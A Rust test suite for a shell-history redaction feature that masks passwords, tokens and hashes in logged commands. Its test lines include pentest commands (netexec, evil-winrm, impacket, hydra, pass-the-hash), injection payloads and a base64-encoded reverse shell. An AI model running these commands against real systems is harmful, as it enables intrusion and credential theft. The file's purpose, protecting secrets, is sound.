//! A line in, and what would be saved out. `$1`, `$2` are the secrets.

use nosh_engage::redact::{Rules, find, mark};
use nosh_line::{Aliases, Options};

struct Mine;

impl Aliases for Mine {
    fn alias(&self, name: &str) -> Option<&str> {
        match name {
            "nx" => Some("proxychains4 -q nxc smb"),
            "S" => Some("sudo"),
            _ => None,
        }
    }
}

fn rules(hashes: bool) -> Rules<'static> {
    Rules {
        hashes,
        options: Options::default(),
        file: &|name| {
            matches!(
                name,
                "creds.txt" | "Existing1" | "token" | "bl0b9f3kD8sQ2mZ7xW4vB1nR"
            )
        },
        aliases: &Mine,
        known: &[],
    }
}

fn saved(line: &str, hashes: bool) -> (String, Vec<String>) {
    let secrets = find(line, &rules(hashes));
    let mut values = Vec::new();
    let text = mark(line, &secrets, |value| {
        values.push(value.to_owned());
        values.len().to_string()
    });
    (text, values)
}

/// The line, what is saved, and the values.
fn hides(cases: &[(&str, &str, &[&str])]) {
    let mut wrong = String::new();
    for (line, wanted, values) in cases {
        let (text, found) = saved(line, true);
        if text != *wanted || found != *values {
            wrong +=
                &format!("\n  {line}\n  got    {text}  {found:?}\n  wanted {wanted}  {values:?}\n");
        }
    }
    assert!(wrong.is_empty(), "{wrong}");
}

fn leaves(lines: &[&str], hashes: bool) {
    let mut wrong = String::new();
    for line in lines {
        let (text, found) = saved(line, hashes);
        if text != *line {
            wrong += &format!("\n  {line}\n  got    {text}  {found:?}\n");
        }
    }
    assert!(wrong.is_empty(), "{wrong}");
}

#[test]
fn the_options_that_take_one() {
    hides(&[
        (
            "nxc smb 10.10.10.5 -u ana -p 'Verano2026!' --shares",
            "nxc smb 10.10.10.5 -u ana -p $1 --shares",
            &["Verano2026!"],
        ),
        (
            "nxc smb x -u ana -p Verano2026",
            "nxc smb x -u ana -p $1",
            &["Verano2026"],
        ),
        (
            "nxc smb x -u ana -p \"Verano 2026\"",
            "nxc smb x -u ana -p \"$1\"",
            &["Verano 2026"],
        ),
        (
            "nxc smb x -u ana -p Ver\\!ano",
            "nxc smb x -u ana -p $1",
            &["Ver!ano"],
        ),
        (
            "nxc smb x -u ana -p 'Ver'\\''ano'",
            "nxc smb x -u ana -p $1",
            &["Ver'ano"],
        ),
        (
            "nxc smb x -u ana -p $'a\\tb'",
            "nxc smb x -u ana -p $1",
            &["a\tb"],
        ),
        (
            "evil-winrm -i 10.10.10.5 -u ana -p 'x y'",
            "evil-winrm -i 10.10.10.5 -u ana -p $1",
            &["x y"],
        ),
        (
            "sshpass -p Secreto1 ssh root@10.0.0.1",
            "sshpass -p $1 ssh root@10.0.0.1",
            &["Secreto1"],
        ),
        (
            "sshpass -pSecreto1 ssh root@10.0.0.1",
            "sshpass -p$1 ssh root@10.0.0.1",
            &["Secreto1"],
        ),
        (
            "nosh log keep nxc smb x -u a -p 'Clave 1'",
            "nosh log keep nxc smb x -u a -p $1",
            &["Clave 1"],
        ),
        (
            "keep nxc smb x -u a -p Clave1",
            "keep nxc smb x -u a -p $1",
            &["Clave1"],
        ),
        (
            "python3 /opt/evil-winrm.py -p x; python3 nxc smb x -p Clave1",
            "python3 /opt/evil-winrm.py -p x; python3 nxc smb x -p $1",
            &["Clave1"],
        ),
        (
            "docker exec -it kali nxc smb x -u a -p Clave1",
            "docker exec -it kali nxc smb x -u a -p $1",
            &["Clave1"],
        ),
        (
            "ssh root@10.0.0.1 mysql -uroot -pClave1",
            "ssh root@10.0.0.1 mysql -uroot -p$1",
            &["Clave1"],
        ),
        (
            "pipx run netexec smb x -u a -p Clave1",
            "pipx run netexec smb x -u a -p $1",
            &["Clave1"],
        ),
        (
            "apksigner sign --ks a.jks --ks-pass pass:Clave1 a.apk",
            "apksigner sign --ks a.jks --ks-pass pass:$1 a.apk",
            &["Clave1"],
        ),
        ("nx x -u a -p Clave1", "nx x -u a -p $1", &["Clave1"]),
        (
            "S nxc smb x -u a -p Clave1",
            "S nxc smb x -u a -p $1",
            &["Clave1"],
        ),
        (
            "sudo sshpass -p 'S 1' ssh x",
            "sudo sshpass -p $1 ssh x",
            &["S 1"],
        ),
        (
            "hydra -l root -p toor ssh://10.0.0.1",
            "hydra -l root -p $1 ssh://10.0.0.1",
            &["toor"],
        ),
        (
            "curl -u admin:s3cret http://x.htb",
            "curl -u admin:$1 http://x.htb",
            &["s3cret"],
        ),
        (
            "smbclient -U 'CORP/ana%Verano1' //10.0.0.1/C$",
            "smbclient -U 'CORP/ana%'$1 //10.0.0.1/C$",
            &["Verano1"],
        ),
        (
            "mysql -uroot -pSecreto -h 10.0.0.1",
            "mysql -uroot -p$1 -h 10.0.0.1",
            &["Secreto"],
        ),
        (
            "mysqldump --password=Secreto db",
            "mysqldump --password=$1 db",
            &["Secreto"],
        ),
        (
            "wpscan --url http://x --api-token abc123",
            "wpscan --url http://x --api-token $1",
            &["abc123"],
        ),
        (
            "ldapsearch -x -D cn=a -w Pass1 -b dc=x",
            "ldapsearch -x -D cn=a -w $1 -b dc=x",
            &["Pass1"],
        ),
        (
            "xfreerdp /v:10.0.0.1 /u:ana /p:Verano1 /dynamic-resolution",
            "xfreerdp /v:10.0.0.1 /u:ana /p:$1 /dynamic-resolution",
            &["Verano1"],
        ),
        (
            "mitool --api-key=abcd1234 run",
            "mitool --api-key=$1 run",
            &["abcd1234"],
        ),
        (
            "mitool --password abcd run",
            "mitool --password $1 run",
            &["abcd"],
        ),
        (
            "7z x -pinfected muestra.zip",
            "7z x -p$1 muestra.zip",
            &["infected"],
        ),
        ("zip -P Clave1 a.zip b", "zip -P $1 a.zip b", &["Clave1"]),
        (
            "keytool -list -keystore a.jks -storepass android1",
            "keytool -list -keystore a.jks -storepass $1",
            &["android1"],
        ),
        (
            "openssl rsa -in k.pem -passin pass:Clave1",
            "openssl rsa -in k.pem -passin pass:$1",
            &["Clave1"],
        ),
        (
            "docker login -u ana -p Clave1 reg.x.com",
            "docker login -u ana -p $1 reg.x.com",
            &["Clave1"],
        ),
        (
            "aws configure set aws_secret_access_key wJalrXU/K7/bPx",
            "aws configure set aws_secret_access_key $1",
            &["wJalrXU/K7/bPx"],
        ),
        (
            "htpasswd -nb ana Clave1",
            "htpasswd -nb ana $1",
            &["Clave1"],
        ),
        (
            "adb shell am start -n a.b/.C --es token abc9",
            "adb shell am start -n a.b/.C --es token $1",
            &["abc9"],
        ),
    ]);
}

#[test]
fn who_goes_where() {
    hides(&[
        (
            "impacket-secretsdump 'corp.local/svc:Backup#2024@10.10.10.5' -just-dc",
            "impacket-secretsdump 'corp.local/svc:'$1'@10.10.10.5' -just-dc",
            &["Backup#2024"],
        ),
        (
            "impacket-psexec corp/ana:P4ss@dc01",
            "impacket-psexec corp/ana:$1@dc01",
            &["P4ss"],
        ),
        (
            "psexec.py 'corp/ana:P@ss@10.0.0.1'",
            "psexec.py 'corp/ana:'$1'@10.0.0.1'",
            &["P@ss"],
        ),
        (
            "git clone https://ana:Clave1@git.x.htb/r.git",
            "git clone https://ana:$1@git.x.htb/r.git",
            &["Clave1"],
        ),
        (
            concat!("psql \"postgres:", "//ana:Clave1@db.x.htb:5432/app\""),
            "psql \"postgres://ana:$1@db.x.htb:5432/app\"",
            &["Clave1"],
        ),
        (
            "ftp ftp://ana:cl/ve@10.0.0.1/x",
            "ftp ftp://ana:$1@10.0.0.1/x",
            &["cl/ve"],
        ),
        (
            "curl -x http://u:pp12@127.0.0.1:8080 http://a",
            "curl -x http://u:$1@127.0.0.1:8080 http://a",
            &["pp12"],
        ),
    ]);
}

#[test]
fn what_goes_over_http() {
    hides(&[
        (
            "curl -H 'Authorization: Bearer abc.def' http://x",
            "curl -H 'Authorization: Bearer '$1 http://x",
            &["abc.def"],
        ),
        (
            concat!("curl -H \"Authorization: Basic ", "YWRtaW46eA==\" http://x"),
            "curl -H \"Authorization: Basic $1\" http://x",
            &["YWRtaW46eA=="],
        ),
        (
            "ffuf -u http://x/FUZZ -H 'Cookie: PHPSESSID=abc; a=b' -w creds.txt",
            "ffuf -u http://x/FUZZ -H 'Cookie: '$1 -w creds.txt",
            &["PHPSESSID=abc; a=b"],
        ),
        (
            "curl -H 'X-Api-Key: 12345678'",
            "curl -H 'X-Api-Key: '$1",
            &["12345678"],
        ),
        (
            "curl -b 'session=abcdef' http://x",
            "curl -b $1 http://x",
            &["session=abcdef"],
        ),
        (
            "curl -d 'user=ana&password=Verano1&x=1' http://x",
            "curl -d 'user=ana&password='$1'&x=1' http://x",
            &["Verano1"],
        ),
        (
            "curl -d '{\"user\":\"ana\",\"password\": \"Verano1\"}' http://x",
            "curl -d '{\"user\":\"ana\",\"password\": \"'$1'\"}' http://x",
            &["Verano1"],
        ),
        (
            "curl -d \"{\\\"password\\\":\\\"Verano1\\\"}\" http://x",
            "curl -d \"{\\\"password\\\":\\\"$1\\\"}\" http://x",
            &["Verano1"],
        ),
        (
            "curl 'http://x/a?token=abc123&b=1'",
            "curl 'http://x/a?token='$1'&b=1'",
            &["abc123"],
        ),
        (
            "curl -d '<u>a</u><password>Verano1</password>' http://x",
            "curl -d '<u>a</u><password>'$1'</password>' http://x",
            &["Verano1"],
        ),
        (
            concat!(
                "jwt_tool eyJhbGciOiJIUzI1NiJ9",
                ".eyJzdWIiOiIxIn0",
                ".c2lnbmF0dXJl -T"
            ),
            "jwt_tool $1 -T",
            &[concat!(
                "eyJhbGciOiJIUzI1NiJ9",
                ".eyJzdWIiOiIxIn0",
                ".c2lnbmF0dXJl"
            )],
        ),
    ]);
}

#[test]
fn variables_and_tokens() {
    hides(&[
        (
            "export GITHUB_TOKEN=abcdef",
            "export GITHUB_TOKEN=$1",
            &["abcdef"],
        ),
        (
            "DB_PASSWORD='a b' ./run.sh",
            "DB_PASSWORD=$1 ./run.sh",
            &["a b"],
        ),
        (
            "env PGPASSWORD=x1y2 psql -h x",
            "env PGPASSWORD=$1 psql -h x",
            &["x1y2"],
        ),
        ("PASS=Verano1", "PASS=$1", &["Verano1"]),
        (
            "docker run -e MYSQL_ROOT_PASSWORD=toor1 mysql",
            "docker run -e MYSQL_ROOT_PASSWORD=$1 mysql",
            &["toor1"],
        ),
        (
            concat!("echo ghp", "_aB3dE5gH7jK9mN1pQ3sT5vW7yZ9bC1dE3fG5"),
            "echo $1",
            &[concat!("ghp", "_aB3dE5gH7jK9mN1pQ3sT5vW7yZ9bC1dE3fG5")],
        ),
        (
            "mitool x9Kd72LmQ0vB8sTz4WnR6yPc1 a",
            "mitool $1 a",
            &["x9Kd72LmQ0vB8sTz4WnR6yPc1"],
        ),
        (
            "echo 'Clave 1' | sudo -S id",
            "echo $1 | sudo -S id",
            &["Clave 1"],
        ),
        (
            "echo 'ana:Clave1' | sudo chpasswd",
            "echo 'ana:'$1 | sudo chpasswd",
            &["Clave1"],
        ),
        ("sudo -S id <<< Clave1", "sudo -S id <<< $1", &["Clave1"]),
        (
            "printf '%s' Clave1 | docker login --password-stdin",
            "printf '%s' $1 | docker login --password-stdin",
            &["Clave1"],
        ),
    ]);
}

#[test]
fn lines_inside_lines() {
    hides(&[
        (
            "x=$(curl -u ana:Clave1 http://x)",
            "x=$(curl -u ana:$1 http://x)",
            &["Clave1"],
        ),
        (
            "echo \"$(sshpass -p 'Clave 1' ssh x)\"",
            "echo \"$(sshpass -p $1 ssh x)\"",
            &["Clave 1"],
        ),
        (
            "ssh root@10.0.0.1 'mysql -uroot -pClave1 -e x'",
            "ssh root@10.0.0.1 'mysql -uroot -p'$1' -e x'",
            &["Clave1"],
        ),
        (
            "bash -c \"nxc smb x -u a -p 'Clave 1'\"",
            "bash -c \"nxc smb x -u a -p '$1'\"",
            &["Clave 1"],
        ),
        (
            "msfconsole -q -x 'use a/b; set SMBPass Clave1; run'",
            "msfconsole -q -x 'use a/b; set SMBPass '$1'; run'",
            &["Clave1"],
        ),
        (
            "cat > .env <<EOF\nDB_PASSWORD=Clave1\nEOF",
            "cat > .env <<EOF\nDB_PASSWORD=$1\nEOF",
            &["Clave1"],
        ),
        (
            "for h in a b; do nxc smb $h -u a -p Clave1; done",
            "for h in a b; do nxc smb $h -u a -p $1; done",
            &["Clave1"],
        ),
        (
            "nxc smb a -u a -p Clave1 && nxc smb b -u b -p Clave2 | tee x",
            "nxc smb a -u a -p $1 && nxc smb b -u b -p $2 | tee x",
            &["Clave1", "Clave2"],
        ),
        (
            "mitool --token=\"abc\"def x",
            "mitool --token=$1 x",
            &["abcdef"],
        ),
        (
            "smbclient -U ana%\"$user\"Clave1 x",
            "smbclient -U ana%\"$user\"$1 x",
            &["Clave1"],
        ),
    ]);
}

#[test]
fn a_secret_is_one_wherever_it_is() {
    hides(&[
        (
            "echo 'Verano2026!' >> x; nxc smb x -u a -p 'Verano2026!'",
            "echo $1 >> x; nxc smb x -u a -p $2",
            &["Verano2026!", "Verano2026!"],
        ),
        (
            "nxc smb x -u admin -p admin # admin",
            "nxc smb x -u admin -p $1 # admin",
            &["admin"],
        ),
    ]);
    let known = ["Clave 1!".to_owned(), "abc".to_owned()];
    let rules = Rules {
        known: &known,
        ..rules(true)
    };
    let line = "echo \"es 'Clave 1!'\" $(grep Clave\\ 1! abc) # Clave 1!";
    let secrets = find(line, &rules);
    assert_eq!(
        mark(line, &secrets, |_| "S".to_owned()),
        "echo \"es '$S'\" $(grep $S abc) # $S"
    );
}

/// Every line the specs offer, with a password in its holes.
#[test]
fn the_templates_of_the_specs() {
    use nosh_spec::TemplatePiece::{Hole, Text};
    const NT: &str = "31d6cfe0d16ae931b73c59d7e0c089c0";
    let mut wrong = String::new();
    let mut count = 0;
    for template in nosh_spec::templates() {
        let mut secret = false;
        let mut line = String::new();
        for piece in template.pieces() {
            match piece {
                Text(text) => line += &text,
                Hole(hole) => {
                    let name = hole.kind.name();
                    secret |= matches!(name, "password" | "nthash" | "token" | "cookie");
                    line += match name {
                        "password" => "Clave1x",
                        "nthash" => NT,
                        "token" | "cookie" => "a1b2c3d4",
                        "target" | "host" | "ip" => "10.10.10.5",
                        "user" => "ana",
                        "domain" => "corp.local",
                        "url" => "https://x.htb",
                        "wordlist" => "/usr/share/w/rockyou.txt",
                        "port" | "ports" => "445",
                        _ => "x",
                    };
                }
            }
        }
        let (text, found) = saved(&line, true);
        let left = ["Clave1x", NT, "a1b2c3d4"].iter().any(|s| text.contains(s));
        if left || found.is_empty() == secret {
            wrong += &format!("\n  {line}\n  got {text} {found:?}\n");
        }
        count += 1;
    }
    assert!(wrong.is_empty(), "{wrong}");
    assert!(count > 50, "{count}");
}

/// Nothing that is typed breaks it, and what it saves has nothing left to hide.
#[test]
fn thrown_with_dice() {
    let pieces = [
        "nxc smb x -u a -p ",
        "'",
        "\"",
        "Verano2026!",
        " ",
        "$",
        "{",
        "}",
        "(",
        ")",
        "\\",
        "`",
        "https://a:b1c2@x.htb/",
        "curl -H ",
        "Authorization: Bearer ",
        "ñ",
        "🕸",
        "=",
        ":",
        "@",
        "\n",
        "<<EOF\n",
        "EOF\n",
        "password",
        "--token",
        "|",
        ";",
        "&",
        "%",
        "eyJhbGciOi",
        ".",
        "bash -c ",
        "$'",
        "aad3b435b51404eeaad3b435b51404ee",
        "echo ",
        "sudo -S ",
        "<<<",
        "export ",
        "API_KEY",
        "/",
        "~",
        "*",
        "\u{fffc}",
        "[",
        "]",
        "#",
        ",",
        "x9Kd72LmQ0vB8sTz4WnR6yPc1",
    ];
    let mut seed: u64 = 0x9E37_79B9_7F4A_7C15;
    let mut dice = |n: usize| {
        seed ^= seed << 13;
        seed ^= seed >> 7;
        seed ^= seed << 17;
        usize::try_from(seed % n as u64).unwrap()
    };
    let rounds = std::env::var("ROUNDS").map_or(20_000, |r| r.parse().unwrap());
    let mut left = 0;
    for _ in 0..rounds {
        let line: String = (0..=dice(14)).map(|_| pieces[dice(pieces.len())]).collect();
        let (once, _) = saved_as_shell(&line);
        let (twice, _) = saved_as_shell(&once);
        if once != twice {
            left += 1;
            if std::env::var_os("SHOW").is_some() {
                eprintln!("{line:?}\n  {once:?}\n  {twice:?}");
            }
        }
    }
    // Quotes left open change what the rest of the line is.
    assert!(left * 100 < rounds, "{left} of {rounds}");
}

fn saved_as_shell(line: &str) -> (String, usize) {
    let secrets = find(line, &rules(true));
    let mut count = 0;
    let text = mark(line, &secrets, |_| {
        count += 1;
        format!("NOSH_SECRET_{count}")
    });
    (text, count)
}

#[test]
fn hashes() {
    let nt = "31d6cfe0d16ae931b73c59d7e0c089c0";
    let both = format!("aad3b435b51404eeaad3b435b51404ee:{nt}");
    let lines = [
        format!("nxc smb x -u ana -H {nt}"),
        format!("impacket-psexec -hashes :{nt} corp/ana@10.0.0.1"),
        format!("evil-winrm -i x -u ana -H {nt}"),
        format!("hashcat -m 1000 {nt} creds.txt"),
        format!("echo {both}"),
        "hashcat -m 13100 '$krb5tgs$23$*svc$CORP$http/x*$63386d22d359fe42' creds.txt".to_owned(),
        "echo '$6$salt$abcdefghijklmnop' > h".to_owned(),
        format!("xfreerdp /v:x /u:a /pth:{nt}"),
    ];
    for line in &lines {
        let (text, found) = saved(line, true);
        assert_eq!(found.len(), 1, "{line}: {text}");
        assert!(
            !text.contains("d16ae931") && !text.contains("63386d22"),
            "{text}"
        );
    }
    // Whoever works with them can say so in the settings.
    let lines: Vec<&str> = lines.iter().map(String::as_str).collect();
    leaves(&lines, false);
    // The password it came to be is one anyway.
    let (text, _) = saved(&format!("john {nt}:Verano1"), false);
    assert_eq!(text, format!("john {nt}:$1"));
}

#[test]
fn what_is_not_a_secret() {
    leaves(
        &[
            "ls -la",
            "",
            "   ",
            "nmap -p 22,80 -sC -sV -oA scan/full 10.10.10.5",
            "nmap -p- --min-rate 5000 10.10.10.0/24",
            "ssh -p 2222 root@10.0.0.1",
            "scp -P 22 root@10.0.0.1:/etc/passwd .",
            "mkdir -p a/b/c",
            "cp -p a b",
            "docker run -p 8080:80 nginx",
            "docker run -d -p 3306:3306 mysql",
            "apksigner sign --ks a.jks --ks-pass env:KEY_PASS a.apk",
            "ffuf -u http://x -d 'user=USER&password=PASS' -w u.txt:USER -w p.txt:PASS",
            "ps -p 1234",
            // Files with them, and words of the tool.
            "nxc smb x -u users.txt -p passwords.txt",
            "nxc smb x -u users.txt -p creds.txt",
            "nxc smb x -u ana -p Existing1",
            "nxc smb x -u ana -p ''",
            "nxc smb x -u ana -p $PASS",
            "nxc smb x -u ana -p \"$PASS\" -d $DOMAIN",
            "hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://10.0.0.1",
            "ffuf -u http://x/ -d 'user=admin&password=FUZZ' -w creds.txt",
            "hydra x http-post-form '/login:user=^USER^&pass=^PASS^:Invalid'",
            "cat /etc/passwd",
            "less password.txt",
            "grep -ri password .",
            "grep -r 'password=' src",
            "cd ~/bypass/tokens",
            "mysql -u root -p",
            "ssh-keygen -t ed25519 -f k -N ''",
            "export PASSWORD_FILE=/run/secrets/db",
            "export TOKEN_URL=https://x.com/oauth/token",
            "TOKEN=$(cat token) ./run",
            "export TOKEN=~/token",
            "cat > .env <<EOF\nDB_PASSWORD=$PASS\nURL=http://a:${NOSH_SECRET_1}@b.c\nEOF",
            "MAX_TOKENS=4096 ./run",
            "echo $PWD; PWD=/tmp ls",
            "wpscan --url http://x --passwords rockyou.txt",
            "mitool --password-file x",
            "mitool --token-stdin --verbose",
            "mitool --password --verbose",
            // The payloads of a password field are what is being tested.
            "curl -d \"user=a&password=' or 1=1-- -\" http://x",
            "curl -d 'user=a&password=<script>alert(1)</script>' http://x",
            "curl -d '{\"password\":{\"$ne\":1}}' http://x",
            // Hosts, URLs and addresses.
            "curl http://x.htb:8080/a?b=1",
            "git clone git@github.com:org/repo.git",
            "ssh ana@10.0.0.1",
            "mail -s x mailto:ana@x.com",
            "docker pull nginx:1.25@sha256:4c0fdaa8b6341bfdeca5f18f7837462c80cff90527ee35ef185571e1c327beac",
            "npm i alias@npm:foo@1.2.3",
            "curl -H 'Host: x.htb' -H 'X-Forwarded-For: 127.0.0.1' http://x",
            "curl -H 'Content-Type: application/json' http://x",
            // What is long, and is the name of something.
            "git checkout 3f2a9c1d5e7b8a6c4d2f1e0b9a8c7d6e5f4a3b2c",
            "git show 3f2a9c1d5e7b8a6c4d2f1e0b9a8c7d6e5f4a3b2c:src/main.rs",
            "curl http://x/api/objects/123e4567-e89b-12d3-a456-426614174000",
            "curl http://x/api/objects/507f1f77bcf86cd799439011",
            "vim reporte-olmeca-2026-12-26-final-v2.md",
            "cat MyVeryLongFileNameForTheReport2026Final.docx",
            "cat bl0b9f3kD8sQ2mZ7xW4vB1nR",
            "mitool bl0b9f3kD8sQ2mZ7xW4vB1nR",
            "adb install com.banco.movil-1.2.3-release.apk",
            // A payload in base64 says what it is.
            "echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC43LzQ0NDQgMD4mMQ== | base64 -d",
            "for i in {1..254}; do ping -c1 10.10.14.$i; done",
            "awk '{print $1}' x | sort -u",
            "tar xzf a.tgz && cd a && ./configure --prefix=/usr",
            "echo 'one: two' # a comment",
            "date +%s:%N",
            "target set 10.10.10.5",
        ],
        true,
    );
}

/// Whatever is typed, it does not break, and what is not a secret stays.
#[test]
fn halves_of_lines() {
    let lines = [
        "nxc smb 10.10.10.5 -u ana -p 'Verano2026!' --shares",
        "curl -d \"{\\\"password\\\":\\\"Verano1\\\"}\" -H 'Authorization: Bearer ñandú.eyJ' http://a:b@c/",
        "echo \"$(sshpass -p $'a\\x41' ssh x 'mysql -pñ')\" <<< 'x' | sudo -S id <<EOF\na\nEOF",
    ];
    for line in lines {
        for (at, _) in line.char_indices() {
            let _ = saved(&line[..at], true);
            let _ = saved(&line[at..], true);
        }
    }
}

/// The line that is saved runs like the one that was typed, once each variable
/// has its value.
#[test]
fn a_saved_line_runs_the_same() {
    let lines = [
        "print -rl -- --password 'Verano 2026!' x",
        "print -rl -- 'corp.local/svc:Back'\\''up #2024@10.10.10.5' b",
        "print -rl -- https://ana:Cla\\$ve@git.x.htb/r.git",
        "print -rl -- '{\"password\": \"a $b `c`\"}'",
        "print -rl -- \"{\\\"password\\\": \\\"a b\\\"}\" $'token=a\\tb&password=x\\'yz'",
        "PASS='*'; print -rl -- \"Authorization: Bearer abc:def\"",
        "print -rl -- password=abc:h '--token=abc[1]'x",
    ];
    for line in lines {
        let secrets = find(line, &rules(true));
        assert!(!secrets.is_empty(), "{line}");
        let mut count = 0;
        let text = mark(line, &secrets, |_| {
            count += 1;
            format!("S{count}")
        });
        let run = |line: &str, values: bool| {
            let mut command = std::process::Command::new("zsh");
            // Without a single program to run: only `print` is needed.
            command.args(["-fc", &format!("path=()\n{line}")]);
            for (at, secret) in secrets.iter().enumerate().filter(|_| values) {
                command.env(format!("S{}", at + 1), &secret.value);
            }
            command.output().ok()
        };
        let (Some(typed), Some(again)) = (run(line, false), run(&text, true)) else {
            eprintln!("skipped: no zsh");
            return;
        };
        assert_eq!(
            String::from_utf8_lossy(&typed.stdout),
            String::from_utf8_lossy(&again.stdout),
            "{line}\n{text}\n{}",
            String::from_utf8_lossy(&again.stderr)
        );
        for secret in &secrets {
            assert!(!text.contains(&secret.value), "{text}");
        }
    }
}
